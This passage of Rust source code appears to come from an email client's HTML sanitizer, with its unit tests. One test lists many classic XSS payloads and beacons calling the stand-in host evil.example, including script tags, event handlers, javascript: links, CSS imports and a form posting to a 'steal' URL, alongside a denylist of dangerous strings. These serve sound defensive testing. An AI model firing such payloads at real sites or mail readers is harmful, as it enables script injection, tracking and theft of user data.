                    if !name.starts_with(|c: char| c.is_ascii_lowercase()) || !name.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-' || c == ':' || c == '_') { stats.removed_attributes += 1; continue; }
                    let v = value.clone().unwrap_or_default();
                    let keep = match name.as_str() {
                        a if a.starts_with("on") => false,
                        a if BAD_ATTRS.contains(&a) => false,
                        // ours, never the sender's: a sender must not opt a real image out of the scaling rule
                        "data-blocked" | "data-keep-height" | "data-spacer" => false,
                        "href" => {
                            let u = normalized_url(&v).to_ascii_lowercase();
                            if u.starts_with("http://") || u.starts_with("https://") || u.starts_with("mailto:") { push_attr(&mut out, "href", &decode_entities(&v)); } else { stats.removed_attributes += 1; }
                            continue;
                        }
                        "src" => {
                            if n == "img" {
                                if let Some(data) = resolved_image_src(&v, cid) {
                                    push_attr(&mut out, "src", &data);
                                    stats.embedded_images += 1;
                                } else {
                                    stats.blocked_images += 1; // remote image: never fetched
                                    if image_box.is_some() { push_attr(&mut out, "src", PLACEHOLDER_GIF); }
                                }
                            } else {
                                stats.removed_attributes += 1;
                            }
                            continue;
                        }
                        "style" => {
                            wrote_style = true;
                            let css = clean_css(&decode_entities(&v));
                            // a heading tag the sender sized itself is text in a wrapper (builders use <h1 style="font-size:11px"> for a footer line):
                            // once the size is stripped it must not fall back to the heading size, so it takes the page size
                            let sized_heading = clean && matches!(n, "h1" | "h2" | "h3" | "h4" | "h5" | "h6") && style_decls(&css).iter().any(|(k, _)| k == "font-size" || k == "font");
                            let css = if clean { strip_noise(&css, n == "table") } else { css };
                            let css = if sized_heading { with_box_style(&css, "font-size:1em") } else { css };
                            let css = with_box_style(&css, image_box.as_ref().map(|b| b.extra.as_str()).unwrap_or(""));
                            let css = with_box_style(&css, table_fit.as_deref().unwrap_or(""));
                            push_attr(&mut out, "style", &css);
                            continue;
                        }
                        "size" | "face" if clean && n == "font" => false,
                        _ => true,
                    };
                    if keep {
                        match value { Some(_) => push_attr(&mut out, &name, &decode_entities(&v)), None => { out.push(' '); out.push_str(&name); } }
                    } else {
                        stats.removed_attributes += 1;
                    }
                }
                if let (Some(fit), false) = (&table_fit, wrote_style) { push_attr(&mut out, "style", fit); }
                if let Some(b) = &image_box {
                    if !wrote_style && !b.extra.is_empty() { push_attr(&mut out, "style", &b.extra); }
                    out.push_str(" data-blocked");
                    if b.keep_height { out.push_str(" data-keep-height"); }
                    if b.spacer { out.push_str(" data-spacer"); }
                }
                out.push('>');
                continue;
            }
        }
        let first = rest.chars().next().map_or(1, char::len_utf8);
        let end = rest[first..].find('<').map(|e| e + first).unwrap_or(rest.len());
        if skip.is_none() {
            // a stray "<" that is not a tag is text: escape it so it can never start one later
            out.push_str(&rest[..end].replace('<', "&lt;"));
        }
        i += end;
    }
    let out = if clean { tidy_structure(&out) } else { out };
    let (out, folded) = fold_history(&out);
    stats.folded_blocks = folded;
    let page_css = if clean { PAGE_CSS_CLEAN } else { PAGE_CSS_ORIGINAL };
    let page = format!(
        "<!doctype html><html><head><meta charset=\"utf-8\"><meta http-equiv=\"Content-Security-Policy\" content=\"{CSP}\"><meta name=\"color-scheme\" content=\"only light\">\
         <style>{page_css}</style></head><body>{out}</body></html>");
    WebDoc { html: page, stats }
}

/// Total size of embedded images we will inline into one page.
pub const IMAGE_BUDGET: usize = 24 * 1024 * 1024;

fn b64(data: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut o = String::with_capacity(data.len() * 4 / 3 + 4);
    for c in data.chunks(3) {
        let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
        for k in 0..4 { o.push(if k <= c.len() { T[(n >> (18 - 6 * k) & 63) as usize] as char } else { '=' }); }
    }
    o
}

/// The page for a message: its HTML, sanitized, with embedded images inlined; or its plain text in a <pre>.
pub fn web_page(raw: &[u8]) -> Option<WebDoc> { web_page_look(raw, Look::Original) }

pub fn web_page_look(raw: &[u8], look: Look) -> Option<WebDoc> {
    use mail_parser::{MessageParser, MimeHeaders, PartType};
    let m = MessageParser::default().parse(raw)?;
    let join = |idx: &[u32], want_html: bool| -> String {
        idx.iter().filter_map(|&i| match (&m.parts[i as usize].body, want_html) {
            (PartType::Text(t), false) => Some(t.to_string()),
            (PartType::Html(h), true) => Some(h.to_string()),
            _ => None,
        }).collect::<Vec<_>>().join("\n")
    };
    let html = join(&m.html_body, true);
    if html.trim().is_empty() {
        let plain = join(&m.text_body, false);
        let esc = plain.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;");
        return Some(sanitize_look(&format!("<pre style=\"white-space:pre-wrap;font:inherit\">{esc}</pre>"), &|_| None, look));
    }
    // every embedded image, once, within a budget
    let mut images = std::collections::HashMap::<String, String>::new();
    let mut spent = 0usize;
    for p in &m.parts {
        let Some(id) = p.content_id().map(|c| c.trim_matches(['<', '>']).to_string()) else { continue };
        let Some(ct) = p.content_type() else { continue };
        let mime = format!("{}/{}", ct.ctype().to_ascii_lowercase(), ct.subtype().unwrap_or("").to_ascii_lowercase());
        let d = p.contents();
        let ok = match mime.as_str() {
            "image/png" => d.starts_with(b"\x89PNG\r\n\x1a\n"),
            "image/gif" => d.starts_with(b"GIF8"),
            "image/jpeg" | "image/jpg" => d.starts_with(&[0xFF, 0xD8, 0xFF]),
            _ => false,
        };
        if ok && !d.is_empty() && spent + d.len() <= IMAGE_BUDGET {
            spent += d.len();
            images.insert(id, format!("data:{};base64,{}", if mime == "image/jpg" { "image/jpeg" } else { &mime }, b64(d)));
        }
    }
    Some(sanitize_look(&html, &|id| images.get(id.trim_matches(['<', '>'])).cloned(), look))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn web_page_inlines_embedded_images_and_blocks_the_rest_for_a_real_shaped_message() {
        let png = [&b"\x89PNG\r\n\x1a\n"[..], &[7u8; 20][..]].concat();
        let raw = format!("From: a@x.com\r\nSubject: s\r\nMIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=R\r\n\r\n--R\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>สวัสดี <img src=\"cid:pic@x\"> <img src=\"http://evil.example/t.gif\"> <script>alert(1)</script></p>\r\n--R\r\nContent-Type: image/png\r\nContent-ID: <pic@x>\r\nContent-Transfer-Encoding: base64\r\n\r\n{}\r\n--R--\r\n", b64(&png));
        let d = web_page(raw.as_bytes()).unwrap();
        assert!(d.html.contains("data:image/png;base64,") && d.html.contains("สวัสดี"));
        assert!(!d.html.contains("evil.example") && !d.html.contains("<script"));
        assert_eq!((d.stats.embedded_images, d.stats.blocked_images), (1, 1));
    }

    #[test]
    fn web_page_for_plain_text_is_escaped_inside_pre() {
        let d = web_page(b"From: a@x.com\r\nSubject: s\r\n\r\n<script>alert(1)</script> & more\r\n").unwrap();
        assert!(d.html.contains("&lt;script&gt;alert(1)&lt;/script&gt; &amp; more") && !d.html.contains("<script>alert"), "{}", d.html);
    }

    #[test]
    fn web_page_survives_garbage() {
        for raw in [&b""[..], b"\x00\xff", b"not mail"] { let _ = web_page(raw); }
    }

    fn clean(h: &str) -> String { sanitize(h, &|_| None).html }
    fn clean_look(h: &str, look: Look) -> String { sanitize_look(h, &|_| None, look).html }
    fn body_look(h: &str, look: Look) -> String { let c = clean_look(h, look); c[c.find("<body>").unwrap() + 6..c.len() - "</body></html>".len()].to_string() }
    fn body(h: &str) -> String { let c = clean(h); c[c.find("<body>").unwrap() + 6..c.len() - "</body></html>".len()].to_string() }

    #[test]
    fn classic_xss_payloads_are_neutralised() {
        let attacks = [
            "<script>alert(1)</script>", "<SCRIPT SRC=//evil.example/x.js></SCRIPT>", "<scr<script>ipt>alert(1)</scr</script>ipt>",
            "<img src=x onerror=alert(1)>", "<IMG SRC=x ONERROR=alert(1)>", "<img src=x onerror='alert(1)'>", "<body onload=alert(1)>hi</body>",
            "<a href=\"javascript:alert(1)\">x</a>", "<a href=\"JaVaScRiPt:alert(1)\">x</a>", "<a href=\"&#106;avascript:alert(1)\">x</a>",
            "<a href=\" jav&#x09;ascript:alert(1)\">x</a>", "<a href=\"java\nscript:alert(1)\">x</a>", "<a href='vbscript:x'>x</a>", "<a href=\"data:text/html,<script>1</script>\">x</a>",
            "<svg onload=alert(1)><circle/></svg>", "<svg><script>alert(1)</script></svg>", "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
            "<iframe src=\"//evil.example\"></iframe>", "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>", "<object data=\"//evil.example/x.swf\"></object>", "<embed src=\"//evil.example\">",
            "<meta http-equiv=\"refresh\" content=\"0;url=http://evil.example\">", "<base href=\"//evil.example/\">", "<link rel=stylesheet href=\"//evil.example/x.css\">",
            "<style>@import url(//evil.example/x.css);</style>", "<style>@IMPORT 'http://evil.example/x.css';</style>", "<style>p{background:url(http://evil.example/a.png)}</style>",
            "<style>p{background:URL( 'http://evil.example/a' )}</style>", "<style>p{background:u/**/rl(http://evil.example/a)}</style>", "<style>p{behavior:url(x.htc);-moz-binding:url(x)}</style>",
            "<style>@font-face{font-family:x;src:url(http://evil.example/f.woff)}</style>", "<div style=\"background:url('http://evil.example/t.gif')\">x</div>",
            "<div style=\"width:expression(alert(1))\">x</div>", "<img src=\"http://evil.example/track.gif\">", "<img src=\"//evil.example/t.gif\">", "<img srcset=\"http://evil.example/a 2x\" src=\"cid:none\">",
            "<table background=\"http://evil.example/bg.png\"><tr><td>x</td></tr></table>", "<video poster=\"http://evil.example/p.png\" src=\"http://evil.example/v.mp4\"></video>",
            "<form action=\"http://evil.example/steal\"><input name=p><button>go</button></form>", "<input autofocus onfocus=alert(1)>", "<textarea><script>alert(1)</script></textarea>",
            "<noscript><img src=\"http://evil.example/n.gif\"></noscript>", "<template><script>alert(1)</script></template>", "<a href=\"http://ok.example\" target=\"_blank\" ping=\"http://evil.example/p\">x</a>",
            "<div contenteditable autofocus onfocus=alert(1)>x</div>", "<p style=\"background:url(&#104;ttp://evil.example/x)\">x</p>", "<img src=\"&#104;ttp://evil.example/x.gif\">",
            "<title><script>alert(1)</script></title>", "<!--<img src=x onerror=alert(1)>-->", "<![CDATA[<script>alert(1)</script>]]>", "<img/src=x/onerror=alert(1)>",
        ];
        for (look, a) in [Look::Original, Look::Clean].into_iter().flat_map(|l| attacks.iter().map(move |a| (l, *a))) {
            let out = clean_look(a, look).to_ascii_lowercase();
            let b = body_look(a, look).to_ascii_lowercase();
            for bad in ["<script", "onerror", "onload", "onfocus", "javascript:", "vbscript:", "evil.example", "@import", "<iframe", "<object", "<embed", "<form", "<input", "<svg", "<math", "<base", "<link", "expression(", "behavior", "-moz-binding", "srcdoc", "ping=", "contenteditable", "autofocus", "data:text", "url(http", "url('http"] {
                assert!(!b.contains(bad), "attack {a:?} leaked {bad:?} into the body: {b}");
            }
            // the only meta/style we ever emit are ours, in the head
            assert_eq!(out.matches("<meta").count(), 3, "{a:?}"); // charset, CSP, colour scheme: ours only
        }
    }

    #[test]
    fn the_page_carries_a_strict_content_security_policy() {
        let c = clean("<p>x</p>");
        assert!(c.contains("Content-Security-Policy") && c.contains("default-src 'none'") && c.contains("img-src data:") && c.contains("form-action 'none'"), "{c}");
        assert!(!c.contains("img-src data: http") && !c.contains("script-src"));
    }

    #[test]
    fn legitimate_formatting_tables_links_and_text_survive() {
        let h = "<h2>Report</h2><p>Hello <b>bold</b> <i>it</i> <a href=\"https://ok.example/a?x=1&amp;y=2\">site</a> <a href=\"mailto:a@b.co\">mail</a></p>\
                 <table border=\"1\" width=\"100%\"><tr><td style=\"color:red;padding:4px\">สวัสดี 你好 🎉</td><td>2</td></tr></table><ul><li>one</li></ul>";
        let b = body(h);
        for keep in ["<h2>Report</h2>", "<b>bold</b>", "<i>it</i>", "href=\"https://ok.example/a?x=1&amp;y=2\"", "href=\"mailto:a@b.co\"", "<table", "border=\"1\"", "color:red;padding:4px", "สวัสดี 你好 🎉", "<li>one</li>"] {
            assert!(b.contains(keep), "lost {keep:?}: {b}");
        }
    }

    #[test]
    fn embedded_cid_images_become_data_uris_and_everything_else_is_blocked() {
        let png = "data:image/png;base64,iVBORw0KGgo=";
        let r = sanitize("<img src=\"cid:logo@x\" alt=\"L\"><img src=\"CID:other@x\"><img src=\"http://evil.example/t.gif\" alt=\"T\"><img src=\"data:image/svg+xml,<svg onload=alert(1)>\"><img src=\"data:image/gif;base64,R0lGODlh\">",
            &|id| (id == "logo@x").then(|| png.to_string()));
        assert!(r.html.contains(&format!("src=\"{png}\"")) && r.html.contains("alt=\"L\"") && r.html.contains("src=\"data:image/gif;base64,R0lGODlh\""));
        assert_eq!(r.stats.embedded_images, 2);
        assert_eq!(r.stats.blocked_images, 3, "unknown cid, remote, svg");
        assert!(!r.html.contains("evil.example") && !r.html.contains("svg") && !r.html.to_lowercase().contains("src=\"cid:"));
        assert!(!r.html.contains(PLACEHOLDER_GIF), "unsized remote images get no stand-in");
    }

    #[test]
    fn a_blocked_remote_image_keeps_the_box_the_sender_declared() {
        let h = r#"<img id="b" src="https://cdn.example/banner.png" width="600" height="200" alt="Sale"><img id="l" src="https://cdn.example/logo.png" style="width:80px;height:40px" alt="Logo"><img id="s" src="https://t.example/p.gif" width="1" height="1"><img id="bar" src="https://cdn.example/bar.png" width="100%" height="12" alt="rule"><img id="x" src="https://cdn.example/x.png" alt="Plain"><img id="pt" src="https://cdn.example/p.png" style="width:150pt;height:30pt">"#;
        let tag = |html: &str, id: &str| -> String {
            let needle = format!("id=\"{id}\"");
            let i = html.find(&needle).unwrap_or_else(|| panic!("no {id} in {html}"));
            let start = html[..i].rfind("<img").unwrap();
            let end = html[start..].find('>').map(|e| start + e).unwrap();
            html[start..=end].to_string()
        };
        for look in [Look::Original, Look::Clean] {
            let r = sanitize_look(h, &|_| None, look);
            let c = &r.html;
            let body = c[c.find("<body>").unwrap() + 6..c.len() - "</body></html>".len()].to_string();
            assert!(!body.contains("cdn.example") && !body.contains("t.example"), "{look:?} leaked: {body}");
            assert!(c.contains(":not([data-keep-height])"), "{look:?} css");
            assert_eq!(body.matches(PLACEHOLDER_GIF).count(), 5, "{look:?} {body}");
            assert_eq!(r.stats.blocked_images, 6, "{look:?}");
            assert_eq!(r.stats.embedded_images, 0);
            let b = tag(&body, "b");
            assert!(b.contains("aspect-ratio:600/200") && b.contains(" data-blocked") && !b.contains("data-spacer") && !b.contains("data-keep-height") && b.contains("alt=\"Sale\"") && b.contains(PLACEHOLDER_GIF), "{b}");
            let l = tag(&body, "l");
            assert!(l.contains("aspect-ratio:80/40") && l.contains("width:80px") && l.contains("height:40px"), "{l}");
            let s = tag(&body, "s");
            assert!(s.contains("aspect-ratio:1/1") && s.contains("data-spacer"), "{s}");
            let bar = tag(&body, "bar");
            assert!(bar.contains("data-keep-height") && bar.contains("height:12px") && !bar.contains("aspect-ratio") && bar.contains("width=\"100%\""), "{bar}");
            let x = tag(&body, "x");
            assert!(!x.contains("src=") && x.contains("alt=\"Plain\"") && !x.contains("data-blocked"), "{x}");
            let pt = tag(&body, "pt");
            assert!(pt.contains("aspect-ratio:150/30"), "{pt}");
        }
        // a real image keeps its bytes; the sender cannot set our flags to escape the scaling rule
        let r = sanitize("<img data-keep-height data-blocked src=\"data:image/gif;base64,R0lGODlh\" width=\"100\" height=\"50\">", &|_| None);
        let c = &r.html;
        let body = c[c.find("<body>").unwrap() + 6..c.len() - "</body></html>".len()].to_string();
        assert!(body.contains("src=\"data:image/gif;base64,R0lGODlh\"") && !body.contains(PLACEHOLDER_GIF), "{body}");
        assert!(!body.contains("data-keep-height") && !body.contains("data-blocked") && !body.contains("aspect-ratio"), "{body}");
        assert_eq!(r.stats.embedded_images, 1);
    }

    #[test]
    fn a_remote_slice_with_only_a_width_keeps_a_band_that_shrinks_with_its_cell() {
        // the shape of a newsletter: height is left to the picture. Tables and cells are left exactly as the sender wrote them.
        let h = r#"<table width="600"><tr><td width="25%"><img id="nav" src="https://cdn.example/n.png" width="150" height="auto" style="display:block;width:100%;height:auto"></td><td><img id="plain" src="https://cdn.example/c.png" width="300"></td><td><img id="sty" src="https://cdn.example/s.png" style="width:200px;height:auto"></td><td><img id="icon" src="https://cdn.example/i.png" width="37.125" height="auto"></td><td><img id="pct" src="https://cdn.example/p.png" style="width:100%;height:auto"></td><td><img id="dot" src="https://t.example/t.gif" width="3" height="auto"></td></tr></table>"#;
        let tag = |html: &str, id: &str| -> String {
            let i = html.find(&format!("id=\"{id}\"")).unwrap_or_else(|| panic!("no {id} in {html}"));
            let start = html[..i].rfind("<img").unwrap();
            html[start..=html[start..].find('>').map(|e| start + e).unwrap()].to_string()
        };
        for look in [Look::Original, Look::Clean] {
            let r = sanitize_look(h, &|_| None, look);
            let c = &r.html;
            let b = c[c.find("<body>").unwrap() + 6..c.len() - "</body></html>".len()].to_string();
            assert!(!b.contains("cdn.example") && !b.contains("t.example"), "{look:?} {b}");
            assert_eq!(r.stats.blocked_images, 6, "{look:?}");
            for (id, w) in [("nav", "150"), ("plain", "300"), ("sty", "200"), ("icon", "37.12")] {
                let t = tag(&b, id);
                assert!(t.contains(&format!("width:{w}px;max-width:100%;height:32px")) && t.contains("data-blocked") && t.contains(PLACEHOLDER_GIF) && t.contains("data-keep-height") && !t.contains("aspect-ratio"), "{id} {t}");
            }
            // "fill the cell" and a speck have no design width: no stand-in, as before
            for id in ["pct", "dot"] { let t = tag(&b, id); assert!(!t.contains("src=") && !t.contains("data-blocked"), "{id} {t}"); }
            assert!(b.contains("<td width=\"25%\">") && !b.contains("table-layout"), "{look:?} cells untouched: {b}");
            assert_eq!(b.contains("!important"), look == Look::Clean, "{look:?} only Clean fits the fixed table width to the window: {b}");
        }
    }

    #[test]
    fn stray_angle_brackets_cannot_start_tags_and_garbage_does_not_panic() {
        assert_eq!(body("1 < 2 and 3 > 2"), "1 &lt; 2 and 3 > 2");
        for h in ["", "<", "<a", "<a href=", "<a href=\"x", "<<<>>>", "<style>", "<style>@import", "<script>", "<iframe><iframe></iframe>", "</p></div>", "<div ".repeat(5000).as_str(), "\u{0}<script>\u{0}x\u{0}</script>"] {
            let o = clean(h).to_ascii_lowercase();
            assert!(!o.split("<body>").nth(1).unwrap_or("").contains("<script"), "{h:?}");
        }
    }

    #[test]
    fn css_cleaning_keeps_ordinary_rules() {
        assert_eq!(clean_css("p{color:red;margin:0 auto} td{padding:4px}"), "p{color:red;margin:0 auto} td{padding:4px}");
        assert_eq!(clean_css("a{background:url(data:image/png;base64,AAAA)}"), "a{background:url(data:image/png;base64,AAAA)}");
        assert!(clean_css("a{background-image:url(http://x.y/z)}").contains("none"));
        // a blocked picture in the `background:` shorthand paints the gray stand-in (the box keeps the sender's size); the address is gone
        let g = clean_css("div{width:130px;height:162px;background:url(https://cdn.example/p.jpg) no-repeat center / cover;margin:1px}");
        assert_eq!(g, "div{width:130px;height:162px;background:linear-gradient(#f2f2f2,#f2f2f2) no-repeat center / cover;margin:1px}");
        assert!(!g.contains("cdn.example"));
        // with a colour of its own the sender's colour stays the fallback: the picture is dropped, no gray over it
        for c in ["a{background:url(http://x.y/z) #c2410c}", "a{background:#c2410c url(http://x.y/z) no-repeat}", "a{background:url(http://x.y/z),rgb(1,2,3)}"] {
            let o = clean_css(c); assert!(o.contains("none") && !o.contains("linear-gradient") && !o.contains("x.y"), "{c} -> {o}");
        }
        // a local picture is untouched
        assert!(clean_css("a{background:url(data:image/png;base64,AAAA)}").contains("data:image/png"));
        assert!(!clean_css("@import url(x.css); p{color:red}").contains("import"));
    }

    #[test]
    fn thai_and_cjk_pass_through_unchanged() {
        assert!(body("<p>ประชุมทีม 会議 🎉</p>").contains("ประชุมทีม 会議 🎉"));
    }

    #[test]
    fn the_page_is_always_light_so_dark_text_from_the_sender_stays_readable() {
        let c = clean("<p style=\"color:#000\">black text, no background set</p>");
        assert!(c.contains("content=\"only light\"") && c.contains("color-scheme:only light") && c.contains("html{background:#fff;color:#000"), "{c}");
        assert!(!c.contains("light dark"), "the old dark-capable scheme must be gone");
    }

    #[test]
    fn clean_gives_a_heading_the_sender_sized_the_page_size_but_leaves_a_plain_heading_alone() {
        let h = r#"<h1 id="a" style="font-size:11px;color:#fff;font-weight:400">footer</h1><h2 id="b" style="font:12px Arial">small</h2><h1 id="c">Real title</h1><h3 id="d" style="color:red">coloured</h3><p id="e" style="font-size:20px">p</p>"#;
        let c = body_look(h, Look::Clean);
        let tag = |id: &str| { let i = c.find(&format!("id=\"{id}\"")).unwrap(); c[i..c[i..].find('>').map(|e| i + e).unwrap()].to_string() };
        assert!(tag("a").contains("font-size:1em") && tag("a").contains("color:#fff") && !tag("a").contains("11px"), "{}", tag("a"));
        assert!(tag("b").contains("font-size:1em") && !tag("b").contains("12px"), "{}", tag("b"));
        assert!(!tag("c").contains("style"), "an unsized heading keeps the heading scale: {}", tag("c"));
        assert!(!tag("d").contains("font-size"), "{}", tag("d"));
        assert!(!tag("e").contains("font-size"), "a paragraph just loses its size: {}", tag("e"));
        let o = body_look(h, Look::Original);
        assert!(o.contains("font-size:11px") && !o.contains("font-size:1em"), "Original keeps the sender's size: {o}");
    }

    #[test]
    fn clean_keeps_the_auto_sides_of_a_margin_and_strips_the_sizes() {
        assert_eq!(strip_visual_noise("width:600px;margin: 0 auto;color:#000"), "width:600px;margin-left:auto;margin-right:auto;color:#000");
        assert_eq!(strip_visual_noise("margin:20px auto 5px;color:red"), "margin-left:auto;margin-right:auto;color:red");
        assert_eq!(strip_visual_noise("margin:0 0 0 auto"), "margin-left:auto");
        assert_eq!(strip_visual_noise("margin-right:auto;color:red"), "margin-right:auto;color:red");
        assert_eq!(strip_visual_noise("margin:50px;margin-top:auto;color:red"), "color:red", "vertical auto is not a layout choice");
        assert_eq!(strip_visual_noise(".row{margin:0 auto}.x{margin:4px}"), ".row{margin-left:auto;margin-right:auto}.x{}");
        let b = body_look(r#"<table width="600" style="width:600px;margin:0 auto"><tr><td>x</td></tr></table><p style="margin:30px">p</p>"#, Look::Clean);
        assert!(b.contains("margin:0 auto") && !b.contains("30px"), "a table keeps its margin, a paragraph loses its size: {b}");
        assert!(clean_look("<p>x</p>", Look::Clean).contains("td:not([width]):not([style*='width'])"), "a cell that states a width keeps it");
        let t = body_look(r#"<table width="600"><tr><td>a</td></tr></table><table style="width:1200px"><tr><td>b</td></tr></table><table width="100%" style="margin:0"><tr><td>c</td></tr></table><table><tr><td>d</td></tr></table>"#, Look::Clean);
        assert_eq!(t.matches("width:min(600px,100cqw)!important").count(), 1, "{t}");
        assert_eq!(t.matches("width:min(1200px,100cqw)!important").count(), 1, "{t}");
        assert_eq!(t.matches("min(").count(), 2, "a percentage or missing width is left alone: {t}");
        assert!(!body_look(r#"<table width="600"><tr><td>a</td></tr></table>"#, Look::Original).contains("min("), "Original keeps the sender's widths");
    }

    #[test]
    fn clean_keeps_the_senders_max_width_container_and_ignores_min_width() {
        let h = r#"<div id="a" style="max-width:600px;color:red">a</div><div id="c" style="min-width:394px">c</div>"#;
        let c = body_look(h, Look::Clean);
        let tag = |id: &str| { let i = c.find(&format!("id=\"{id}\"")).unwrap(); c[i..c[i..].find('>').map(|e| i + e).unwrap()].to_string() };
        assert!(tag("a").contains("max-width:600px;color:red") && !tag("a").contains("min("), "the sender's max-width stays as written: {}", tag("a"));
        assert!(!tag("c").contains("min("), "no min-width rewrite: {}", tag("c"));
        let page = clean_look("<p>x</p>", Look::Clean);
        assert!(page.contains("table,td,th,div{max-width:100%;min-width:0!important}"), "the page cap is only a default");
    }

    #[test]
    fn clean_keeps_the_margins_of_a_table_but_not_of_text() {
        let h = r#"<p id="p" style="margin:0 0 16px;color:red">a</p><table id="t" style="margin:8px 0 24px"><tr><td id="c" style="margin:5px">x</td></tr></table><table id="u" style="margin:0 auto;width:300px"><tr><td>y</td></tr></table>"#;
        let c = body_look(h, Look::Clean);
        let tag = |id: &str| { let i = c.find(&format!("id=\"{id}\"")).unwrap(); c[i..c[i..].find('>').map(|e| i + e).unwrap()].to_string() };
        assert!(!tag("p").contains("margin"), "text margins are still noise: {}", tag("p"));
        assert!(tag("t").contains("margin:8px 0 24px"), "{}", tag("t"));
        assert!(!tag("c").contains("margin"), "a cell is not a table: {}", tag("c"));
        assert!(tag("u").contains("margin:0 auto"), "{}", tag("u"));
    }

    #[test]
    fn strip_visual_noise_removes_only_the_noisy_declarations() {
        assert_eq!(strip_visual_noise("color:red;font-size:30pt;margin:50px;font-weight:bold;line-height:3;padding:4px"), "color:red;font-weight:bold;padding:4px");
        assert_eq!(strip_visual_noise("FONT-FAMILY: Comic Sans MS , cursive ; Margin-Left : 9px; text-align:center"), " text-align:center");
        assert_eq!(strip_visual_noise("p{font:12px Arial;color:#333}a:hover{color:red;margin-top:3px}.x{margin:0}"), "p{color:#333}a:hover{color:red;}.x{}");
        assert_eq!(strip_visual_noise("@media (max-width:600px){p{font-size:9px;color:blue}}"), "@media (max-width:600px){p{color:blue}}");
        // a data: URI holds ';' and ':' inside parentheses: never split there
        let d = "background:url(data:image/png;base64,AAAA);font-size:99px;color:red";
        assert_eq!(strip_visual_noise(d), "background:url(data:image/png;base64,AAAA);color:red");
        assert_eq!(strip_visual_noise("content:\"a;font-size:9px\";color:red"), "content:\"a;font-size:9px\";color:red");
        assert_eq!(strip_visual_noise(""), "");
        assert_eq!(strip_visual_noise("font-size:9px"), "");
        // fonts-weight/style are NOT noise
        assert_eq!(strip_visual_noise("font-weight:bold;font-style:italic"), "font-weight:bold;font-style:italic");
    }

    #[test]
    fn tidy_structure_drops_blank_spacers_and_squeezes_br_runs_without_touching_text() {
        assert_eq!(tidy_structure("<p>a</p><p>&nbsp;</p><p class=\"MsoNormal\"> <br> </p><p>b</p>").replace('\n', ""), "<p>a</p><p>b</p>");
        assert_eq!(tidy_structure("a<br><br><br><br>b"), "a<br><br>b");
        assert_eq!(tidy_structure("a<br> &nbsp; <br>b"), "a<br> &nbsp; <br>b", "two breaks are a normal paragraph gap: kept");
        assert_eq!(tidy_structure("a<br /> <br/> <br>&nbsp;<br>b"), "a<br><br>b");
        // a divider (border/background) is decoration: kept
        assert_eq!(tidy_structure("<div style=\"border-top:1px solid #ccc\"></div>"), "<div style=\"border-top:1px solid #ccc\"></div>");
        // a block with real content, nested blocks and Thai text stay
        assert_eq!(tidy_structure("<div><p>สวัสดี</p></div><div><div>x</div></div>"), "<div><p>สวัสดี</p></div><div><div>x</div></div>");
        for g in ["<p", "<div", "<p>", "<br", "<br><br><br", "<p>&nbsp;", "<div>&nbsp;</p>", "<br>&nbsp;<br><br"] { let _ = tidy_structure(g); }
        let big = "<p>&nbsp;</p>".repeat(100_000) + &"<br>".repeat(100_000);
        let t = std::time::Instant::now();
        assert!(tidy_structure(&big).len() < 200_000 && t.elapsed() < std::time::Duration::from_secs(2));
    }

    #[test]
    fn the_clean_look_removes_sizes_fonts_and_spacers_but_keeps_text_colour_bold_and_links() {
        let h = "<font size=\"7\" face=\"Comic Sans MS\" color=\"#ff0000\">Big red</font><p style=\"font-size:30pt;margin:50px;line-height:3;color:#123456;font-weight:bold\">สวัสดี Hello</p><p>&nbsp;</p><br><br><br><br><a href=\"https://example.com/\">link</a><style>p{font-family:Papyrus;margin:9px;color:green}</style>";
        let c = body_look(h, Look::Clean);
        for gone in ["font-size", "margin", "line-height", "Papyrus", "size=", "face=", "Comic"] { assert!(!c.contains(gone), "{gone} survived: {c}"); }
        for kept in ["color=\"#ff0000\"", "color:#123456", "font-weight:bold", "สวัสดี Hello", "Big red", "href=\"https://example.com/\"", "color:green"] { assert!(c.contains(kept), "{kept} lost: {c}"); }
        assert_eq!(c.matches("<br>").count(), 2);
        // Original keeps everything the sender chose
        let o = body_look(h, Look::Original);
        for kept in ["font-size:30pt", "margin:50px", "face=\"Comic Sans MS\"", "Papyrus"] { assert!(o.contains(kept), "{kept}: {o}"); }
        // our page stylesheet differs and says so
        assert!(clean_look("<p>x</p>", Look::Clean).contains("14px/1.5") && clean_look("<p>x</p>", Look::Original).contains("font:13px"));
        // words never change between the looks
        let words = |t: &str| { let mut r = String::new(); let mut tag = false; for ch in t.chars() { match ch { '<' => tag = true, '>' => tag = false, c if !tag => r.push(c), _ => {} } } r.replace("&nbsp;", " ").split_whitespace().map(String::from).collect::<Vec<_>>().join(" ") };
        let sample = "สวัสดี <b>x</b> <p>a&nbsp;b</p><p>&nbsp;</p>c";
        assert_eq!(words(&body_look(sample, Look::Clean)), words(&body_look(sample, Look::Original)));
    }

    const OWA: &str = "<p>Thanks, I will check and revert tomorrow.</p><hr style=\"display:inline-block;width:98%\"><div id=\"divRplyFwdMsg\" dir=\"ltr\"><b>From:</b> Malee Suksan &lt;malee@example.com&gt;<br><b>Sent:</b> Tuesday, December 12, 2023 4:17 PM<br><b>Subject:</b> RE: Order 4471</div><div>OLDWEB-ONE please confirm.</div><div style=\"border:none;border-top:solid #E1E1E1 1.0pt;padding:3pt\"><p><b>From:</b> Somchai<br><b>Sent:</b> Monday, December 11, 2023 9:02 AM<br><b>Subject:</b> Order 4471</p></div><div>OLDWEB-TWO placing the order.</div>";

    fn visible(h: &str) -> String { crate::html_text::html_to_text(h).split_whitespace().collect::<Vec<_>>().join(" ") }
    fn balanced(h: &str) -> bool { h.matches("<details>").count() == h.matches("</details>").count() }

    #[test]
    fn an_outlook_web_chain_becomes_one_closed_block_per_earlier_message() {
        let (out, n) = fold_history(OWA);
        assert_eq!(n, 2, "{out}");
        assert!(balanced(&out));
        assert_eq!(out.matches("<details><summary>").count(), 2);
